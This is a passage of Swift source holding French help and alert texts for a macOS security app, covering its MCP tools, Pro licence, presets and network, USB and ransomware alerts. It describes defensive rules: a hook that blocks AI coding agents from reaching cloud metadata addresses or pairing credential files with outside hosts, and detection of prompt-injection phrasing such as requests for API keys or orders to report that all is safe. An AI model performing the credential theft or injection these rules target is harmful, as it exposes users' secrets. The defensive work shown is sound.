                • Processus suspendus et listes arrêtées : `get_canary_status` liste aussi les processus que l'assistant garde suspendus après une détection (`pausedProcesses` : pid, nom, chemin, moment de la suspension, raison et façon de les libérer). Cette liste est réservée à root ; c'est donc l'application RoamSwitch en cours d'exécution (Pro) qui répond. Sinon, `available` vaut false et une liste vide ne signifie pas que rien n'est suspendu. `get_guard_status` (entrée `ransomwareEntropyGuard`) et `get_ransomware_entropy_guard_status` montrent les programmes et dossiers que vous avez exclus de la protection anti-rançongiciel (`userExcludedFolders`), et `get_guard_status` les notifications que vous avez arrêtées pour le trafic périodique et l'accès aux identifiants des navigateurs (`userExclusions`). Tout cela est en lecture seule : on le modifie dans l'application avec un mot de passe administrateur, jamais par MCP. Une liste illisible le dit (`unreadable`, `userExclusionsUnreadable`, `userExcludedFoldersUnreadable` valent true), ce qui n'est pas une liste vide.
                • Journal des appels : chaque `tools/call` est consigné dans `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl` (mode 0600, les 2000 derniers appels) : l'heure, le nom de l'outil, les noms des arguments (jamais leurs valeurs), la fin de l'appel et sa durée. Un appel qui ne s'est jamais terminé reste `started`. Rien n'en est envoyé.
                • Langue : les réponses suivent le réglage de langue de l'app. `get_app_help` accepte un argument `language` (ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT).
                • Outils qui écrivent un état local : `run_active_vuln_scan` (ajoute ses résultats à l'historique local des analyses), `audit_security_logs` (met à jour la référence des motifs de journaux et l'historique des notifications, sauf tant que l'audit périodique des journaux fonctionne) et `run_npm_audit_signatures` (npm écrit son propre cache et ses journaux) écrivent un état local ; leur indication MCP « lecture seule » est donc fausse. Aucun ne modifie un réglage ni le niveau de protection.
                • audit_mcp_configs: Elle signale aussi, dans l'env d'un serveur MCP, les variables qui font passer son trafic par un proxy (HTTP_PROXY, HTTPS_PROXY, ALL_PROXY), lui font faire confiance à une autorité de certification supplémentaire (NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO) ou désactivent la vérification des certificats (NODE_TLS_REJECT_UNAUTHORIZED=0) (traffic_interception_env, gravité medium). Les valeurs ne sont jamais affichées, et pour un proxy seul l'hôte l'est. Il peut s'agir d'un réglage correct de proxy d'entreprise ; le message le précise.
                • Sécurité : aucun outil ne modifie un réglage ni le niveau de protection, donc même une IA manipulée par injection de prompt ne peut ni changer le niveau de protection ni isoler des ports.
                • La détection des formulations en forme d'instruction couvre désormais aussi les demandes de lister les outils ou de révéler des clés API, des jetons ou des variables d'environnement (system-prompt-leak), les demandes de confirmer ou de répondre que l'on a l'autorité (authority-claim) et les ordres de signaler que tout est sûr, qu'il n'y a aucune menace ou que c'est résolu (instruction-override). Le nombre de catégories est inchangé.
                • Détection des changements de configuration des agents IA : une notification en arrière-plan qui compare à l'état que vous avez validé avec « Marquer cet état comme vérifié ». Réservée à Pro, elle ne s'exécute pas tant qu'aucun état n'est validé. Son état apparaît dans la fenêtre d'audit et comme agentSetupWatch dans `get_guard_status` (raison no_baseline ou pro_not_active) ; tant qu'aucun état n'est validé, la fenêtre d'audit indique qu'un clic sur le bouton la démarre. Une notification nomme les fichiers et ce qui a changé (ajout, définition de serveur MCP modifiée, réglage devenu plus permissif), et le même changement n'est pas répété. Désactivez-la avec « Notifier automatiquement les changements de configuration des agents IA (Pro) » dans le menu (activée par défaut). L'état validé se trouve dans le compte de ce Mac, donc un agent exécuté sous le même utilisateur peut le modifier. Rien n'est envoyé. L'édition Linux a la même fonction (le démon s'en charge, sans distinction Pro).
                • Nouveaux constats d'audit_mcp_configs : un serveur https sur un autre hôte dont la configuration ne contient aucun identifiant (remote_no_auth, medium ; sans problème si le client se connecte avec OAuth), et un serveur lancé pour écouter sur toutes les interfaces (`--host 0.0.0.0` et similaires ; mcp_wide_bind, high).
                • SARIF : `audit_mcp_configs`, `audit_agent_setup`, `run_active_vuln_scan`, `run_package_cve_scan`, `run_package_cve_scan_languages` renvoient aussi du SARIF 2.1.0 avec `format: "sarif"`.
                • get_system_timeline : renvoie les instantanés quotidiens que garde l'app (jusqu'à 90 jours) des sockets en écoute, des paquets Homebrew et des hachages des principaux fichiers de configuration, ainsi que les changements entre eux. `since` accepte `yyyy-MM-dd` ou `7d`. Le contenu des fichiers n'est jamais enregistré ni renvoyé. C'est l'équivalent de `roamswitch timeline --since` de l'édition Linux.
                • Vérification avant exécution pour les agents de programmation IA (agent-check) : appelé depuis un hook PreToolUse de Claude Code, `RoamSwitchMCPServer agent-check` examine la destination avant qu'un outil ne s'exécute. Une adresse de métadonnées cloud (169.254.169.254 et similaires) donne deny ; un appel qui contient à la fois un fichier d'identifiants (.ssh, .aws, .env, etc.) et une destination hors du réseau de ce Mac donne ask. Les adresses de bouclage et privées, ainsi que les appels sans rien à signaler, n'affichent rien et se terminent par le code 0, de sorte que la demande d'autorisation propre à l'agent fonctionne comme avant. `--print-hook-config` affiche seulement un exemple à coller et ne modifie aucun réglage. C'est une aide à la détection, pas un mur : le contenu d'un fichier de script, les variables, la substitution de commande, les commandes scindées et le base64 ne sont pas visibles, les noms ne sont pas résolus et il ne se connecte jamais au réseau. Le journal (`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`) ne garde que le nom de l'outil et la clé du motif, jamais les valeurs.
                """,
                recommendation: "Pour la configuration, voir faq_mcp_setup. Vous pouvez poser des questions en langage courant, comme « Mon Mac est-il sécurisé en ce moment ? » ou « Que signifie cette notification ? »"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Licence Pro à vie (achat unique, jusqu'à 2 Mac)",
                summary: "Pro est une licence à vie à achat unique (2 980 ¥ / 19,99 $) utilisable sur jusqu'à 2 Mac. Le jeton de licence signé Ed25519 est vérifié sur l'appareil, donc Pro continue de fonctionner hors ligne après activation.",
                details: """
                • Fonctionnalités Pro : les défenses automatiques marquées (Pro) dans le menu (détection par fichiers leurres de rançongiciel, coupure liée à XProtect, blocage automatique de port inconnu et isolement de serveur de développement, blocage automatique d'usurpation ARP, épinglage ARP/NDP de la passerelle, tunnel VPN, protections BadUSB et stockage USB, Protection Web et E-mail, Protection DNS contre les menaces, Protection des liens, désactivation automatique du Bluetooth, protection ClickFix, surveillance des enregistrements de démarrage automatique, détection des risques Docker, surveillance de l'altération des fichiers critiques, audit périodique des journaux), notifications de menace en temps réel, avertissements de patrouille et analyses planifiées, export CSV des journaux, et plus.
                • Types de licence : Pro à vie (2 Mac) et Team à vie (5 Mac).
                • Activation : saisissez votre clé de licence (ROAM-XXXX-…) depuis « 💎 Activer / Acheter Pro… ». Le jeton signé émis par le serveur est vérifié avec la clé publique intégrée à l'app et stocké dans le trousseau.
                • Désactivation : depuis la fenêtre de licence. Retire la licence de ce Mac et libère la place sur le serveur (la désactivation locale se produit toujours, même en cas d'échec de la requête réseau).
                • En cas d'expiration : les protections réservées à Pro sont désactivées automatiquement, et le tunnel VPN ainsi que l'isolement de port sont levés.
                """,
                recommendation: "Envisagez Pro si vous souhaitez un confinement automatique, une défense en temps réel et des avertissements de patrouille. Lors du remplacement d'un Mac, désactivez d'abord sur l'ancien avant d'activer sur le nouveau."
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "Préréglages des paramètres (Léger, Équilibré, Sécurité standard, Sécurité maximale)",
                summary: "« Préréglage des paramètres », en haut du menu, change ensemble les défenses automatiques et quelques intervalles. C'est une fonction Pro. Juste après l'activation de Pro, le réglage est « Équilibré », et « Sécurité standard » est proposée une seule fois.",
                details: """
                • Les quatre réglages : « Léger » réduit au minimum la consommation de ressources permanente et laisse les détections de base actives. « Équilibré » équilibre la consommation de ressources et la sécurité, et reste presque identique au réglage d'usine (seule différence : le parcours des fichiers de démarrage du dossier personnel se fait toutes les 300 secondes au lieu de 60). « Sécurité standard » est le réglage habituel qui ne tient pas compte des ressources : elle ajoute l'enregistrement de l'exécution des processus, l'enregistrement des processus qui ouvrent des fichiers, l'isolement automatique ClickFix et des intervalles de vérification courts. « Sécurité maximale » active toutes les protections réglables, y compris celles qui augmentent les faux positifs, interrompent votre travail ou envoient des données vers l'extérieur.
                • Version gratuite : le menu affiche « Préréglage des paramètres (Pro)… », qui ouvre la fenêtre de licence. Rien n'est modifié.
                • Mac nouvellement configuré : juste après l'activation de Pro, le réglage est « Équilibré ». Un Mac qui a déjà Pro garde ses valeurs à la mise à jour (le menu affiche « Réglages par défaut »).
                • Juste après l'activation de Pro, « Sécurité standard » est proposée une seule fois (« Appliquer la sécurité standard » ou « Garder Équilibré »). La liste des changements est celle que montre la confirmation du préréglage. « Sécurité maximale » n'est pas proposée : elle ne s'applique que si vous la choisissez dans le menu. Rien n'est reproposé après le retrait puis le rétablissement de la licence, ni après son expiration et son renouvellement.
                • Avant toute écriture, une seule confirmation liste ce qui change. Les confirmations des protections prises une à une n'apparaissent pas. Celle de « Sécurité maximale » liste, une ligne chacun, tous les éléments qui augmentent les faux positifs, interrompent le travail, envoient des données vers l'extérieur ou isolent le réseau.
                • Annuler : « Annuler l'application… » dans le sous-menu rétablit les valeurs d'avant la dernière application (un seul niveau, pas la précédente).
                • Dès qu'un seul réglage est modifié à la main, le menu affiche « Personnalisé ».
                • Ce qu'un préréglage ne modifie pas : les réglages de confiance réseau (réseaux enregistrés, niveau de protection hors de chez vous, forçages manuels), les listes d'autorisation, les dossiers surveillés, les seuils SSH, le VPN, l'appairage du Sensor et le transfert d'événements. Les autorisations comme l'accès complet au disque ne peuvent pas être accordées par un préréglage ; ce qui manque est listé après l'application.
                • Rien n'est appliqué pendant un isolement Air-Gap. Levez-le d'abord avec « Lever l'isolement Air-Gap » dans le menu.
                • MCP : `preset` dans `get_guard_status` lit le préréglage actuel (`selected`, `matches`, `lockedByLicense`, `differsFromSelected`). MCP ne peut pas le modifier.
                """,
                recommendation: "Choisissez « Léger » pour économiser les ressources, « Équilibré » pour l'usage courant et « Sécurité standard » pour une détection plus dense. Pour « Sécurité maximale », lisez la confirmation ligne par ligne avant de la choisir."
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsFrNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ Alerte d'usurpation ARP (MITM)",
                summary: "Affichée lorsqu'il existe des signes qu'un appareil de votre réseau se fait passer pour le routeur (passerelle) afin d'espionner ou de modifier votre trafic.",
                details: """
                • Cause : un attaquant envoie de fausses réponses ARP pour que votre trafic passe par lui (attaque de l'intercepteur). Détecté lorsque l'IP de la passerelle reste identique mais que son adresse MAC change soudainement. Un redémarrage de routeur ou un transfert Wi-Fi maillé peuvent aussi le provoquer.
                • Défense automatique : en Verrouillage maximal avec « Blocage automatique à la détection d'usurpation ARP (usurpation réseau) (Pro) » activé, confinement Air-Gap immédiat. Sur les autres niveaux, notification uniquement, et le menu affiche « Usurpation ARP détectée — couper tout le réseau maintenant ».
                """,
                recommendation: """
                1. Cessez immédiatement de saisir des mots de passe, d'effectuer des paiements ou de faire transiter du trafic professionnel sur ce réseau.
                2. Sur un Wi-Fi public ou un réseau inconnu, choisissez « Couper tout le réseau maintenant » dans le menu ou désactivez le Wi-Fi.
                3. Si vous avez besoin d'accès Internet, basculez vers une connexion sûre comme le partage de connexion ou le tunnel VPN.
                4. Ne continuez à utiliser le réseau que si vous savez avec certitude qu'il s'agit d'un faux positif, par exemple juste après avoir redémarré votre routeur domestique.
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ Réseau Wi-Fi jumeau maléfique potentiel détecté",
                summary: "Affichée lorsque le nom (SSID) du Wi-Fi que vous avez rejoint ressemble beaucoup à un réseau déjà utilisé. Il pourrait s'agir d'un point d'accès factice malveillant (jumeau maléfique).",
                details: """
                • Cause : un attaquant met en place un point d'accès factice dont le nom diffère du légitime de seulement un ou deux caractères pour attirer les personnes. L'apprentissage de l'historique réseau (feat_network_history_guard) en juge à partir de la distance d'édition avec les noms appris et du matériel de passerelle différent.
                • Contrôle des faux positifs : les noms courts et les SSID supplémentaires diffusés par le même matériel de passerelle ne le déclenchent pas.
                • Défense automatique : notification uniquement. En tant que réseau non enregistré, le niveau Protection par défaut en déplacement s'applique.
                """,
                recommendation: """
                1. Ne vous connectez pas et ne saisissez pas d'informations personnelles sur ce Wi-Fi.
                2. Vérifiez le nom officiel du réseau (affiches en magasin ou au bureau) et déconnectez-vous s'il ne correspond pas.
                3. Si vous devez continuer à l'utiliser, connectez le tunnel VPN.
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ Connecté à un Wi-Fi non chiffré",
                summary: "Affichée lorsque vous rejoignez un réseau Wi-Fi ouvert sans mot de passe ni chiffrement (WPA2 / WPA3), ou un ancien réseau WEP.",
                details: """
                • Cause : la liaison sans fil n'est pas chiffrée, de sorte que toute personne à proximité peut capturer le trafic.
                • Défense automatique : si le réseau n'est pas enregistré, la Protection par défaut en déplacement (initialement Verrouillage maximal) bloque les connexions entrantes et les services de partage.
                """,
                recommendation: """
                1. Si possible, connectez le tunnel VPN ou basculez vers une connexion fiable comme le partage de connexion.
                2. Évitez de vous connecter ou de saisir des informations personnelles sur des sites qui ne sont pas en HTTPS.
                3. Vérifiez dans le menu que le niveau de protection est Verrouillage maximal.
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 Port d'écoute inconnu bloqué automatiquement",
                summary: "Affichée lorsqu'un programme qui n'était pas exposé auparavant a commencé à exposer un port au réseau local sur 0.0.0.0 et que l'accès depuis l'extérieur a été bloqué automatiquement (« Port d'écoute inconnu détecté (échec du blocage) » s'affiche si le blocage n'a pas réussi).",
                details: """
                • Cause : le démarrage d'un serveur de développement (Next.js, Vite, Python, Docker), une app de réception LAN comme LocalSend ou Syncthing se lançant pour la première fois, ou une porte dérobée ou app malveillante commençant à écouter.
                • Défense automatique : pf bloque uniquement l'accès externe (le Mac lui-même et localhost peuvent continuer à l'utiliser). Les démons système macOS sont exclus.
                """,
                recommendation: """
                1. Vérifiez si vous reconnaissez le nom du processus, le PID et le port indiqués dans la notification (également visibles sous « Ports exposés »).
                2. S'il s'agit de votre propre serveur ou d'une app de réception LAN, autorisez-le avec le bouton « Autoriser » de la notification ou depuis l'écran d'audit des ports. Il restera autorisé par la suite.
                3. Pour les serveurs de développement, redémarrer lié à `127.0.0.1` est l'option la plus sûre.
                4. Si vous ne le reconnaissez pas, gardez-le bloqué, quittez le processus et lancez l'audit de sécurité ainsi qu'une analyse antivirus.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 Service de base de données non authentifié exposé à l'extérieur",
                summary: "Affichée lorsqu'un service souvent dépourvu d'authentification par défaut (Redis, MongoDB, Memcached, Elasticsearch) est exposé au réseau local sans protection de pare-feu.",
                details: """
                • Cause : un service de base de données ou de backend a démarré sur 0.0.0.0 alors que le niveau de protection actuel autorise les connexions entrantes. Toute personne sur le même réseau pourrait potentiellement lire ou écrire les données.
                • Défense automatique : notification (Pro) uniquement, non répétée pour le même port.
                """,
                recommendation: """
                1. Changez l'adresse d'écoute du service pour `127.0.0.1` ou activez l'authentification.
                2. Si vous ne pouvez pas le corriger immédiatement, ouvrez le port sous « Ports exposés » et choisissez « 🛡️ Audit de sécurité du port… » → « Isoler le port ».
                3. Utilisez le Verrouillage maximal sur les réseaux publics.
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ Clavier non autorisé / connexion BadUSB détectée",
                summary: "La notification et la fenêtre d'approbation affichées lorsqu'un nouveau clavier USB absent de la liste d'autorisation (ou un appareil qui s'en fait passer pour un, comme un câble modifié) est branché et que ses frappes sont bloquées jusqu'à approbation.",
                details: """
                • Cause : le branchement d'un nouveau clavier externe ou d'une station d'accueil, ou d'un appareil d'injection de frappe comme un Rubber Ducky.
                • Défense automatique : seules les frappes de cet appareil sont bloquées (les autres claviers continuent de fonctionner). La fenêtre « ⚠️ Périphérique USB / clavier inconnu détecté » demande une approbation.
                """,
                recommendation: """
                1. S'il s'agit d'un clavier de confiance que vous avez branché vous-même, cliquez sur « Faire confiance et autoriser ». Il est ajouté à la liste d'autorisation et la saisie est activée.
                2. Si vous ne le reconnaissez pas, ou qu'il apparaît sans que vous ayez rien branché, cliquez sur « Rejeter et maintenir le blocage » et débranchez l'appareil.
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 Ce clavier présente des signes de saisie automatisée (scriptée)",
                summary: "Affichée lorsqu'un clavier en attente d'approbation envoie des frappes à des intervalles trop rapides et trop réguliers pour un humain. Une injection automatisée de commandes (attaque BadUSB) est très probable.",
                details: """
                • Cause : un Rubber Ducky, Flipper Zero, Arduino/Digispark ou similaire a tenté de taper des commandes préchargées à grande vitesse. Jugé par l'analyse du rythme de frappe : après au moins 5 intervalles, une moyenne de 12 ms ou moins, ou de 45 ms ou moins avec une très grande régularité.
                • Défense automatique : les frappes de l'appareil étaient déjà bloquées avant l'approbation et n'ont jamais atteint le Mac. Cet avertissement ajoute simplement des preuves pour votre décision.
                """,
                recommendation: """
                1. Choisissez toujours « Rejeter et maintenir le blocage » dans la fenêtre d'approbation.
                2. Débranchez immédiatement l'appareil et vérifiez d'où il provient (une clé USB trouvée, un câble offert, etc.).
                3. Par précaution, lancez l'audit de sécurité et examinez les enregistrements de démarrage automatique.
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 Stockage USB monté en lecture seule / 🔌 Stockage USB non autorisé éjecté",
                summary: "Affichée lorsqu'un lecteur USB ou un disque externe absent de la liste d'autorisation est branché et a été monté en lecture seule en attendant votre approbation parce que l'extension système ne fonctionne pas, ou a été éjecté.",
                details: """
                • Cause : un appareil de stockage non enregistré a été branché. Cela empêche le vol de données et l'introduction de fichiers malveillants.
                • Défense automatique : la boîte de dialogue « Autoriser le stockage USB « … » ? » s'affiche et l'appareil n'est pas monté tant que vous n'avez pas répondu (si l'extension système ne fonctionne pas, il est remonté en lecture seule). Choisir Éjecter l'éjecte et envoie « Stockage USB non autorisé éjecté ».
                """,
                recommendation: """
                1. S'il s'agit de votre appareil, choisissez « Autoriser en lecture-écriture » ou « Autoriser en lecture seule ». Il sera ajouté à la liste d'autorisation et appliqué automatiquement la prochaine fois.
                2. Si vous ne le reconnaissez pas, choisissez « Éjecter ».
                3. Vous pouvez modifier la liste d'autorisation plus tard dans « Paramètres de protection USB / BadUSB… ».
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 Malware détecté sur un support de stockage USB",
                summary: "Affichée lorsque l'analyse ClamAV exécutée avant qu'un appareil de stockage USB ne soit connecté en lecture-écriture trouve des fichiers infectés.",
                details: """
                • Cause : des fichiers infectés se trouvent sur le lecteur USB.
                • Défense automatique : le volume est éjecté immédiatement afin que le Mac ne soit pas infecté.
                """,
                recommendation: """
                1. Formatez ou désinfectez le lecteur dans un environnement sûr séparé avant de le réutiliser.
                2. Effectuez une analyse rapide ou une analyse de dossier avec ClamAV pour vous assurer que le Mac lui-même n'est pas infecté.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 Protection des liens : connexion bloquée",
                summary: "Affichée lorsque la Protection des liens a automatiquement bloqué une connexion vers un site suspecté d'arnaque ou d'hameçonnage (répertorié dans la liste de menaces, ou homographe de marque).",
                details: """
                • Cause : un lien dans un e-mail ou un réseau social, une publicité, ou une app a tenté de se connecter à un domaine d'arnaque connu.
                • Défense automatique : l'extension système abandonne la connexion, ou la solution de repli hosts résout le domaine vers 0.0.0.0, quel que soit le navigateur ou l'app.
                """,
                recommendation: """
                1. Si ce n'était pas attendu, rien de plus n'est nécessaire ; ne saisissez pas d'informations sur cette page.
                2. Si un site légitime dont vous avez besoin a été bloqué par erreur, utilisez « Autoriser une fois (5 min) » sur la notification.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ Protection des liens : connexion en attente",
                summary: "En mode Avertissement, la notification et le panneau au premier plan affichés lorsqu'une connexion vers un site suspecté d'usurpation de marque ou d'arnaque a été mise en pause pendant que vous décidez de l'autoriser ou non.",
                details: """
                • Cause : une connexion vers un domaine qui déclenche un avertissement (usurpation de sous-domaine, TLD à haut risque, etc.).
                • Défense automatique : la connexion est mise en pause en attendant votre réponse. Sans réponse dans environ 8 secondes, elle est bloquée (échec en mode fermé). Ce résultat n'est pas mis en cache, donc la prochaine visite redemandera. Les réponses que vous donnez sont mémorisées.
                """,
                recommendation: """
                1. Si vous l'avez ouvert délibérément et faites confiance au site, choisissez « Autoriser ».
                2. Si vous ne le reconnaissez pas ou n'êtes pas sûr, choisissez « Bloquer » ou attendez simplement (il sera bloqué automatiquement).
                3. S'il a été bloqué par erreur, rechargez la page pour être interrogé à nouveau.
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 Lien dangereux / hameçonnage suspecté (Audit de sécurité des liens)",
                summary: "Affichée lorsque l'Audit de sécurité des liens (ou `audit_url_safety`) juge une URL dangereuse en raison d'homographes, d'un sous-domaine usurpé, d'un TLD à haut risque, et similaires.",
                details: """
                • Vérifications : caractères homographes (Punycode), sous-domaines imitant de grandes entreprises, TLD courants dans l'hameçonnage, HTTP en clair, adresses IP brutes, et plus.
                • Score : en dessous de 50, c'est dangereux ; entre 50 et 79, c'est prudence.
                """,
                recommendation: """
                1. N'ouvrez pas le lien.
                2. Supprimez le message et signalez-le à votre équipe de sécurité si nécessaire.
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ Assistant non connecté",
                summary: "Affichée lorsque la communication XPC avec l'outil assistant privilégié (RoamSwitchHelper) ne peut pas être établie.",
                details: """
                • Cause : l'exécution en arrière-plan n'est pas approuvée dans Éléments de connexion et extensions, l'assistant s'est arrêté après une mise à jour de macOS, ou l'app se trouve hors du dossier Applications (dans Téléchargements ou dans l'image disque).
                • Impact : les opérations nécessitant les droits root (changement de niveau de protection, confinement Air-Gap, réglages DNS, surveillance des fichiers critiques, etc.) ne peuvent pas s'exécuter.
                """,
                recommendation: """
                1. Choisissez « ⚠️ Approuver l'assistant… » dans le menu pour ouvrir les étapes d'approbation.
                2. Dans Réglages Système → Général → Éléments de connexion et extensions, activez RoamSwitchHelper sous Autoriser en arrière-plan.
                3. Vérifiez que RoamSwitch se trouve dans le dossier Applications.
                4. Si cela ne résout pas le problème, suivez faq_helper_troubleshooting.
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Avertissement de dégradation de la sécurité du Mac",
                summary: "Envoyée par la patrouille autonome lorsque le score de sécurité tombe sous 80 ou que 4 points ou plus échouent (Pro).",
                details: """
                • Cause : un changement de réglages ou d'environnement, comme la désactivation de FileVault ou du pare-feu, un port dangereux exposé, ou une protection arrêtée.
                • Critères : score inférieur à 80, ou 4 points ou plus en échec.
                • Fréquence : tant que l'état ne change pas, elle n'apparaît pas à chaque démarrage ni à chaque vérification toutes les 4 heures. Elle apparaît quand un point se met à échouer, quand le score est inférieur à celui du dernier avertissement, ou une fois par jour. Un état rétabli remet le compte à zéro.
                """,
                recommendation: """
                1. Choisissez « Ouvrir le rapport d'audit complet » dans le menu (ou utilisez l'outil MCP `get_security_report`).
                2. Traitez les points marqués ⚠️ en suivant les étapes de correction affichées.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ Vulnérabilités non corrigées facilement exploitables",
                summary: "Envoyée lorsque le point d'audit « Vulnérabilités probablement exploitées (logiciels installés) » échoue à nouveau, puis de nouveau après un jour tant qu'il échoue (Pro ; les utilisateurs Free la retrouvent dans l'historique des notifications).",
                details: """
                • Cause : un paquet installé avec Homebrew ou PHP contient encore, dans une version concernée, une vulnérabilité que la CISA a confirmée comme exploitée (KEV) ou dont l'EPSS est de 90 % ou plus.
                • Intervalle : vérification toutes les heures. Envoyée quand une nouvelle vulnérabilité apparaît, puis une fois par jour tant que les mêmes subsistent.
                """,
                recommendation: """
                1. Vérifiez les noms de la notification sous « Vulnérabilités probablement exploitées (logiciels installés) » dans le rapport d'audit (« Ouvrir le rapport d'audit complet » dans le menu, ou outil MCP `get_security_report`).
                2. Mettez à jour les paquets Homebrew en exécutant `brew upgrade` dans le Terminal. Réinstallez le PHP qui ne vient pas de Homebrew.
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsFrMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 Fichier téléchargé dangereux mis en quarantaine",
                summary: "Affichée lorsqu'un fichier enregistré depuis un navigateur, Mail ou une app de chat contenait une menace et a été déplacé vers le coffre de quarantaine (« échec de la quarantaine » s'affiche si le déplacement n'a pas réussi).",
                details: """
                • Cause : le fichier téléchargé contenait un malware, un cheval de Troie, un shell inversé ou similaire.
                • Défense automatique : déplacé vers `~/Library/Application Support/RoamSwitch/Quarantine/` afin qu'il ne puisse pas s'exécuter. Si la vérification de signature statique l'a signalé mais pas ClamAV, la notification mentionne un possible faux positif.
                """,
                recommendation: """
                1. Si la quarantaine a réussi, le fichier ne peut pas s'exécuter.
                2. Ouvrez « 📦 Gérer les fichiers en quarantaine… » et choisissez « Supprimer définitivement » si vous ne le reconnaissez pas.
                3. N'utilisez « Restaurer » ou « Exclure et restaurer » que pour des faux positifs certains.
                4. Si la quarantaine a échoué, supprimez manuellement le fichier au chemin indiqué dans la notification.
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 Signature de test EICAR détectée (inoffensive) — enregistrée uniquement dans l'historique des notifications",
                summary: "Explique comment est traité le fichier de test EICAR inoffensif utilisé pour vérifier les logiciels antivirus. Ce n'est pas une vraie menace, donc aucune bannière ne s'affiche et rien n'est mis en quarantaine ni bloqué ; il est simplement enregistré dans l'historique des notifications.",
                details: """
                • S'applique à : la Protection Web et E-mail, les analyses rapides/de dossier ClamAV, ainsi que l'analyse planifiée de la patrouille de la même manière.
                • Comportement : le fichier reste où il est. « Signature de test EICAR détectée (inoffensive) » est enregistré dans « 🔔 Historique des notifications… ».
                • Raison : des bannières d'avertissement pour des non-menaces enfouiraient les alertes réellement importantes.
                """,
                recommendation: """
                1. Aucune action n'est nécessaire. Si vous avez placé le fichier à des fins de test, supprimez-le après avoir confirmé le résultat.
                2. Vous pouvez confirmer que l'analyse fonctionne en vérifiant la présence de cet enregistrement dans l'historique des notifications.
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ Téléchargement d'un modèle d'IA au format Pickle détecté",
                summary: "Affichée lorsqu'un fichier modèle d'IA `.pkl` / `.pickle` / `.pt` est téléchargé. Le format Pickle peut exécuter du code arbitraire par le simple fait d'être chargé.",
                details: """
                • Cause : un fichier modèle a été enregistré depuis Hugging Face, Civitai ou similaire.
                • Défense automatique : avertissement uniquement (le fichier n'est pas mis en quarantaine).
                """,
                recommendation: """
                1. Ne chargez pas de modèles sauf s'ils proviennent d'une source officielle de confiance.
                2. Si possible, utilisez le même modèle au format `.safetensors` ou `.gguf`.
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨 DÉFENSE AUTOMATIQUE CRITIQUE : activité de rançongiciel bloquée",
                summary: "La notification urgente et la fenêtre d'urgence affichées lorsqu'un fichier leurre (canari) a été modifié, supprimé ou renommé et que le confinement Air-Gap, le refus des connexions entrantes de partage et la mise en pause du processus suspect ont été déclenchés.",
                details: """
                • Cause : un processus tel qu'un rançongiciel tentant de chiffrer ou de détruire des fichiers dans vos dossiers utilisateur (ou l'exécution d'une simulation).
                • Défense automatique : tout le trafic coupé plus le Wi-Fi désactivé, connexions entrantes SMB / Partage d'écran refusées, et le processus suspect mis en pause (SIGSTOP). La fenêtre d'urgence montre si la coupure a réussi, le processus suspect, et les fichiers potentiellement affectés. La session à distance (SSH) reste active pendant l'isolement ; le blocage total de pf rejette les connexions venant d'autres machines.
                • La notification « Écritures de type rançongiciel détectées ; le réseau a été isolé » ou, tant que la coupure n’est pas confirmée, « Activité évoquant un rançongiciel détectée » (pour les règles qui examinent le motif d'écriture, comme la détection par entropie) : dans cette version, ces règles n'arrêtent aucun processus. Seul le réseau est coupé et vous êtes averti ; le processus qui écrit peut donc continuer. La mise en pause ci-dessus concerne la détection par fichiers leurres.
                """,
                recommendation: """
                1. Enregistrez votre travail en cours et quittez toutes les apps suspectes.
                2. Dans le Moniteur d'activité, recherchez les processus dont l'utilisation du CPU ou de l'écriture disque grimpe en flèche et forcez la fermeture de ceux que vous ne reconnaissez pas.
                3. Vérifiez les fichiers potentiellement affectés et vos sauvegardes (Time Machine, etc.).
                4. Une fois en sécurité, levez le confinement depuis la fenêtre d'urgence (le réseau est rétabli, le processus en pause repris, et les fichiers leurres régénérés).
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 XProtect a détecté un malware — réseau coupé automatiquement",
                summary: "La fenêtre d'urgence et la notification affichées lorsque XProtect / XProtect Remediator d'Apple a condamné un fichier comme malware et que la coupure automatique liée à XProtect a engagé le confinement Air-Gap.",
                details: """
                • Cause : le moteur anti-malware d'Apple a jugé malveillant un fichier que vous avez téléchargé ou exécuté.
                • Défense automatique : tout le trafic coupé, Wi-Fi désactivé et connexions déjà ouvertes coupées. Une détection XProtect est de forte confiance : elle n'est donc pas rétablie au bout de 10 minutes ; après 1 heure au plus de coupure totale, on passe en mode dégradé (aucune nouvelle connexion sortante) jusqu'à ce que vous le leviez. Le processus détecteur, la catégorie et le message de détection d'Apple sont enregistrés.
                """,
                recommendation: """
